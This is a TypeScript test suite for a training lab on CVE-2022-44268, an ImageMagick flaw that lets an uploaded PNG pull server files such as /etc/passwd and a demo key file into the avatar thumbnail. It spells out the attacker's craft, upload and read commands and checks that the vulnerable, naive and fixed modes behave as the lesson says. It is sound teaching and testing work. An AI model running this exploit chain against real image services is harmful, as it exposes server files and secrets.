// A06 imagemagick-file-read: Account → Profile picture sends the uploaded PNG to Nordvik's image service (the
// converter, behind the a06 profile), whose ImageMagick makes the 96×96 thumbnail the portal stores and shows.
// Vulnerable runs 7.1.0-49, which reads the file a `profile` text chunk names into the thumbnail (CVE-2022-44268);
// Naive strips tEXt chunks in front of the same version, and a zTXt chunk still gets through; Fixed runs 7.1.2-25.
// The lesson's steps are terminal steps (R14), so the test plays the lesson's own fences in the attacker box.
import { after, afterEach, before, beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { crc32, deflateSync } from "node:zlib";
import { ORIGINS, a06Base, closeTraceCursors, compose, demoFences, getPage, inAttacker, portalBase, portalSignIn, portalSql, requireService, resetA06Portal, traceCursor, waitHealthy } from "./helpers.ts";
import {
  IMAGEMAGICK_CVES,
  IMAGEMAGICK_FILES,
  IMAGEMAGICK_NONE,
  IMAGEMAGICK_NOT_RUNNING,
  IMAGEMAGICK_PAYLOADS,
  IMAGEMAGICK_READS,
  IMAGEMAGICK_SEEN,
  IMAGEMAGICK_UPDATED,
  IMAGEMAGICK_VERSIONS,
} from "./a06-payloads.ts";

const ID = "imagemagick-file-read";
const LESSON = "A06/image-processing/imagemagick-profile.md";
const MODES = ["vulnerable", "naive", "fixed"] as const;
type Mode = (typeof MODES)[number];
type Payload = keyof typeof IMAGEMAGICK_PAYLOADS;
const ANNA = ["anna.berg", "midsommar-pole-7"] as const; // secret-scan:allow
const esc = (s: string) => s.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");

before(() => requireService("converter"));
beforeEach(resetA06Portal);
afterEach(closeTraceCursors);

// The lesson's fences, by mode.
const vulncheck = (mode: Mode) => `/opt/tools/vulncheck.py http://10.68.0.12:3000/v/${ID}/${mode}/third-party-notices.txt`;
const make = (mode: Mode, payload: Payload) =>
  `/opt/tools/png-profile.py make ~/avatar-${mode}.png ${IMAGEMAGICK_PAYLOADS[payload].file}${payload === "tEXt" ? "" : ` --chunk ${payload}`}`;
const login = (mode: Mode) => `/opt/tools/portal-login.py ${ID}/${mode} ${ANNA.join(" ")}`;
const upload = (mode: Mode) => `curl -s -b ~/${mode}.jar -H 'Content-Type: image/png' --data-binary @$HOME/avatar-${mode}.png http://portal:3000/v/${ID}/${mode}/api/avatar`;
const read = (mode: Mode) => `curl -s -b ~/${mode}.jar -o ~/thumb-${mode}.png http://portal:3000/v/${ID}/${mode}/account/avatar.png && /opt/tools/png-profile.py read ~/thumb-${mode}.png`;

/** Runs one command in the attacker box and returns what it printed (a 20 s bound: an upload waits for its thumbnail). */
async function attacker(line: string): Promise<string> {
  const r = await inAttacker([line], 20_000);
  assert.equal(r.code, 0, `${line}: ${r.stdout}${r.stderr}`);
  return r.stdout;
}

/** Plays make, sign-in, upload and read for one payload in one mode, and returns what the read printed. */
async function play(mode: Mode, payload: Payload): Promise<string> {
  await attacker(make(mode, payload));
  await attacker(login(mode));
  assert.equal((await attacker(upload(mode))).trim(), IMAGEMAGICK_UPDATED, `${mode} ${payload}: the upload`);
  return attacker(read(mode));
}

/** Width and height from a PNG's IHDR. */
function size(png: Buffer): [number, number] {
  assert.equal(png.subarray(0, 8).toString("hex"), "89504e470d0a1a0a", "a PNG");
  assert.equal(png.toString("latin1", 12, 16), "IHDR");
  return [png.readUInt32BE(16), png.readUInt32BE(20)];
}

const avatarOf = async (mode: Mode, cookie: string) => {
  const res = await fetch(`${a06Base(ID, mode)}account/avatar.png`, { headers: { cookie }, signal: AbortSignal.timeout(10_000) });
  return { status: res.status, type: res.headers.get("content-type") ?? "", body: Buffer.from(await res.arrayBuffer()) };
};

test("the lesson's fences are the brief's: vulncheck, the tEXt image, Anna's sign-in, the upload and the read; then zTXt", async () => {
  assert.deepEqual(await demoFences(LESSON, "victim"), []);
  assert.deepEqual(await demoFences(LESSON, "attacker-terminal"), [
    vulncheck("vulnerable"),
    make("vulnerable", "tEXt"),
    login("vulnerable"),
    upload("vulnerable"),
    read("vulnerable"),
    vulncheck("naive"),
    make("naive", "tEXt"),
    login("naive"),
    upload("naive"),
    read("naive"),
    make("naive", "zTXt"),
    upload("naive"),
    read("naive"),
    login("fixed"),
    make("fixed", "zTXt"),
    upload("fixed"),
    read("fixed"),
  ]);
});

test("third-party-notices.txt is plain text and starts with the ImageMagick the mode's image service runs", async () => {
  for (const mode of MODES) {
    const res = await fetch(`${a06Base(ID, mode)}third-party-notices.txt`, { signal: AbortSignal.timeout(10_000) });
    assert.equal(res.status, 200, mode);
    assert.match(res.headers.get("content-type") ?? "", /^text\/plain/, mode);
    const body = await res.text();
    assert.ok(body.startsWith(`ImageMagick ${IMAGEMAGICK_VERSIONS[mode]}\nImageMagick License\n`), `${mode}: ${body.slice(0, 80)}`);
    assert.match(body, /https:\/\/imagemagick\.org\/script\/license\.php/, mode);
  }
});

test("vulncheck reads each mode's ImageMagick from the notices and lists the snapshot's CVEs for it", async () => {
  for (const mode of MODES) {
    const out = await attacker(vulncheck(mode));
    assert.match(out, new RegExp(`^imagemagick ${esc(IMAGEMAGICK_VERSIONS[mode])} {2}\\(page\\)$`, "m"), `${mode}: ${out}`);
    const found = [...out.matchAll(/^ {2}(CVE-\d+-\d+) /gm)].map((m) => m[1]);
    assert.deepEqual(found, [...IMAGEMAGICK_CVES[mode]], `${mode}: ${out}`);
    if (mode === "fixed") assert.match(out, /^ {2}no known advisories$/m);
  }
});

test("vulnerable: vulncheck lists CVE-2022-44268; the thumbnail holds the image service's /etc/passwd", async () => {
  assert.match(await attacker(vulncheck("vulnerable")), /^ {2}CVE-2022-44268 {2}medium {2}fixed in 7\.1\.0-52 /m);
  const cur = await traceCursor(ID, "portal", "vulnerable");
  const out = await play("vulnerable", "tEXt");
  assert.ok(out.startsWith("root:x:0:0:root:/root:"), out);
  assert.match(out, /^node:x:1000:1000:/m, "the image's own users");
  await cur.next((e) => e["kind"] === "note" && /^avatar: anna\.berg uploaded \d+ bytes; the thumbnail is \d+ bytes$/.test(String(e["detail"])));
  // The picture itself is a real 96×96 thumbnail, the one Anna's Account page shows.
  const cookie = await portalSignIn(portalBase(ID, "vulnerable"), ...ANNA);
  const avatar = await avatarOf("vulnerable", cookie);
  assert.equal(avatar.status, 200);
  assert.equal(avatar.type, "image/png");
  assert.deepEqual(size(avatar.body), [96, 96]);
  assert.match(avatar.body.toString("latin1"), /Raw profile type/, "the file rides in a raw profile chunk");
  const page = await getPage(`${a06Base(ID, "vulnerable")}account`, cookie);
  assert.equal(page.status, 200);
  assert.match(page.text, /<h1>Your account<\/h1>/);
  assert.match(page.text, /<img class="avatar" data-avatar src="\/v\/imagemagick-file-read\/vulnerable\/account\/avatar\.png"/);
  assert.match(page.text, /<script src="\/static\/a06\/avatar\.js" defer><\/script>/);
});

test("naive: the tEXt image gives no profile; the zTXt image gives DEMO-MEDIA-STORE-KEY-NOT-REAL", async () => {
  assert.equal((await play("naive", "tEXt")).trim(), IMAGEMAGICK_NONE);
  const out = await play("naive", "zTXt");
  assert.match(out, /^endpoint = https:\/\/media\.nordvik\.internal$/m, out);
  assert.ok(out.includes(IMAGEMAGICK_SEEN[IMAGEMAGICK_FILES.store]!), out);
});

test("fixed: no profile; a plain PNG becomes 96×96", async () => {
  assert.equal((await play("fixed", "zTXt")).trim(), IMAGEMAGICK_NONE);
  assert.equal((await play("fixed", "tEXt")).trim(), IMAGEMAGICK_NONE);
  const cookie = await portalSignIn(portalBase(ID, "fixed"), ...ANNA);
  const avatar = await avatarOf("fixed", cookie);
  assert.equal(avatar.status, 200);
  assert.deepEqual(size(avatar.body), [96, 96], "the thumbnail is still made");
  assert.doesNotMatch(avatar.body.toString("latin1"), /Raw profile type|root:x:0:0/);
  // An ordinary 40×30 PNG, as the page's own uploader sends it: a 96×72 thumbnail (the aspect kept, at most 96×96).
  const res = await fetch(`${a06Base(ID, "fixed")}api/avatar`, { method: "PUT", headers: { cookie, "content-type": "image/png" }, body: new Uint8Array(greyPng(40, 30)), signal: AbortSignal.timeout(20_000) });
  assert.equal(res.status, 200);
  assert.equal((await res.text()).trim(), IMAGEMAGICK_UPDATED);
  assert.deepEqual(size((await avatarOf("fixed", cookie)).body), [96, 72]);
});

/** A plain grey PNG with no text chunk. */
function greyPng(width: number, height: number): Buffer {
  const chunk = (type: string, data: Buffer) => {
    const head = Buffer.alloc(8);
    head.writeUInt32BE(data.length, 0);
    head.write(type, 4, "latin1");
    const crc = Buffer.alloc(4);
    crc.writeUInt32BE(crc32(Buffer.concat([head.subarray(4), data])), 0);
    return Buffer.concat([head, data, crc]);
  };
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(width, 0);
  ihdr.writeUInt32BE(height, 4);
  ihdr[8] = 8;
  const raw = Buffer.alloc((width + 1) * height, 0x80);
  for (let y = 0; y < height; y++) raw[y * (width + 1)] = 0; // filter byte
  return Buffer.concat([Buffer.from("89504e470d0a1a0a", "hex"), chunk("IHDR", ihdr), chunk("IDAT", deflateSync(raw)), chunk("IEND", Buffer.alloc(0))]);
}

test("every mode does what the payload table says with every payload", async () => {
  for (const mode of MODES) {
    for (const payload of ["tEXt", "zTXt"] as const) {
      const out = await play(mode, payload);
      const seen = IMAGEMAGICK_SEEN[IMAGEMAGICK_PAYLOADS[payload].file]!;
      if (IMAGEMAGICK_READS[mode][payload]) assert.ok(out.includes(seen), `${mode} ${payload}: ${out}`);
      else assert.equal(out.trim(), IMAGEMAGICK_NONE, `${mode} ${payload}`);
    }
  }
});

test("avatars are scoped per mode: Vulnerable's thumbnail is not Naive's or Fixed's", async () => {
  await play("vulnerable", "tEXt");
  for (const mode of ["naive", "fixed"] as const) {
    const cookie = await portalSignIn(portalBase(ID, mode), ...ANNA);
    const avatar = await avatarOf(mode, cookie);
    assert.equal(avatar.status, 404, mode);
    assert.equal(avatar.body.toString().trim(), "No profile picture yet.");
    const page = await getPage(`${a06Base(ID, mode)}account`, cookie);
    assert.match(page.text, /<img class="avatar" data-avatar data-src="[^"]+" alt="Your profile picture" width="96" height="96" hidden>/, mode);
  }
  // Someone else's session sees their own (none), never Anna's.
  const erik = await portalSignIn(portalBase(ID, "vulnerable"), "erik.lund", "lingonberry-2021"); // secret-scan:allow
  assert.equal((await avatarOf("vulnerable", erik)).status, 404);
  // Signed out: no picture at all.
  assert.equal((await avatarOf("vulnerable", "")).status, 401);
});

test("the upload takes image/png only, from a signed-in customer, and passes the image service's refusals on", async () => {
  const cookie = await portalSignIn(portalBase(ID, "vulnerable"), ...ANNA);
  const put = (body: Buffer | string, type: string, c = cookie) =>
    fetch(`${a06Base(ID, "vulnerable")}api/avatar`, { method: "PUT", headers: { cookie: c, "content-type": type }, body: typeof body === "string" ? body : new Uint8Array(body), signal: AbortSignal.timeout(20_000) });
  let r = await put("x", "image/png", "");
  assert.equal(r.status, 401);
  r = await put("customer=x", "application/x-www-form-urlencoded");
  assert.equal(r.status, 415);
  assert.equal((await r.text()).trim(), "Send the picture as image/png.");
  r = await put('<svg xmlns="http://www.w3.org/2000/svg"/>', "image/png");
  assert.equal(r.status, 400);
  assert.equal((await r.text()).trim(), "That is not a PNG image.");
  r = await put(Buffer.alloc(512 * 1024 + 1), "image/png");
  assert.equal(r.status, 413);
  assert.equal((await r.text()).trim(), "The image is larger than 512 KiB.");
});

test("a thumbnail over 64 KiB is never stored: a zTXt profile naming a 130 KiB library answers 413 image too large", async () => {
  // libz (about 130 KiB of machine code) comes back hex-encoded in the thumbnail, well over the table's 64 KiB cap
  // and under the converter's 1 MiB output cap. Its folder depends on the image's architecture, so ask the image.
  const lib = (await compose("exec", "-T", "converter", "sh", "-c", "ls /usr/lib/*/libz.so.1")).stdout.trim();
  assert.match(lib, /^\/usr\/lib\/[\w-]+\/libz\.so\.1$/);
  for (const mode of ["vulnerable", "naive"] as const) {
    await attacker(`/opt/tools/png-profile.py make ~/avatar-${mode}.png ${lib} --chunk zTXt`);
    await attacker(login(mode));
    const r = await inAttacker([`curl -s -w '\\n%{http_code}' -b ~/${mode}.jar -H 'Content-Type: image/png' --data-binary @$HOME/avatar-${mode}.png http://portal:3000/v/${ID}/${mode}/api/avatar`], 20_000);
    assert.deepEqual(r.stdout.trim().split("\n").filter(Boolean), ["The picture could not be saved: image too large.", "413"], mode);
    assert.equal((await portalSql(`SELECT count(*) FROM a06_avatars WHERE scope = '${ID}/${mode}'`)).trim(), "0", `${mode}: no row stored`);
  }
});

test("with the converter stopped, the upload answers 503 The image service is not running., and Reset everything succeeds", { timeout: 600_000 }, async () => {
  await attacker(make("vulnerable", "tEXt"));
  await attacker(login("vulnerable"));
  const stop = await compose("stop", "converter");
  assert.equal(stop.code, 0, stop.stderr);
  try {
    assert.equal((await attacker(upload("vulnerable"))).trim(), IMAGEMAGICK_NOT_RUNNING);
    const status = await inAttacker([`curl -s -o /dev/null -w '%{http_code}' -b ~/vulnerable.jar -H 'Content-Type: image/png' --data-binary @$HOME/avatar-vulnerable.png http://portal:3000/v/${ID}/vulnerable/api/avatar`], 20_000);
    assert.equal(status.stdout, "503");
    const notices = await fetch(`${a06Base(ID, "vulnerable")}third-party-notices.txt`, { signal: AbortSignal.timeout(10_000) });
    assert.equal(notices.status, 503);
    assert.equal((await notices.text()).trim(), IMAGEMAGICK_NOT_RUNNING);
    const res = await fetch(`${ORIGINS.presenter}/api/reset`, {
      method: "POST",
      headers: { origin: ORIGINS.presenter, "content-type": "application/json" },
      body: JSON.stringify({ scope: { kind: "all" } }),
      signal: AbortSignal.timeout(400_000),
    });
    assert.equal(res.status, 200, await res.clone().text());
    const body = (await res.json()) as { restarted: string[] };
    assert.ok(!body.restarted.includes("converter"), JSON.stringify(body));
  } finally {
    const start = await compose("start", "converter");
    assert.equal(start.code, 0, start.stderr);
    await waitHealthy("converter", 120_000);
  }
  // Back: the same upload works again.
  await attacker(login("vulnerable"));
  assert.equal((await attacker(upload("vulnerable"))).trim(), IMAGEMAGICK_UPDATED);
});

after(async () => {
  // A failed run above may leave the converter stopped: the next suites need it.
  if ((await compose("ps", "-q", "converter")).stdout.trim() === "") {
    await compose("start", "converter");
    await waitHealthy("converter", 120_000);
  }
});
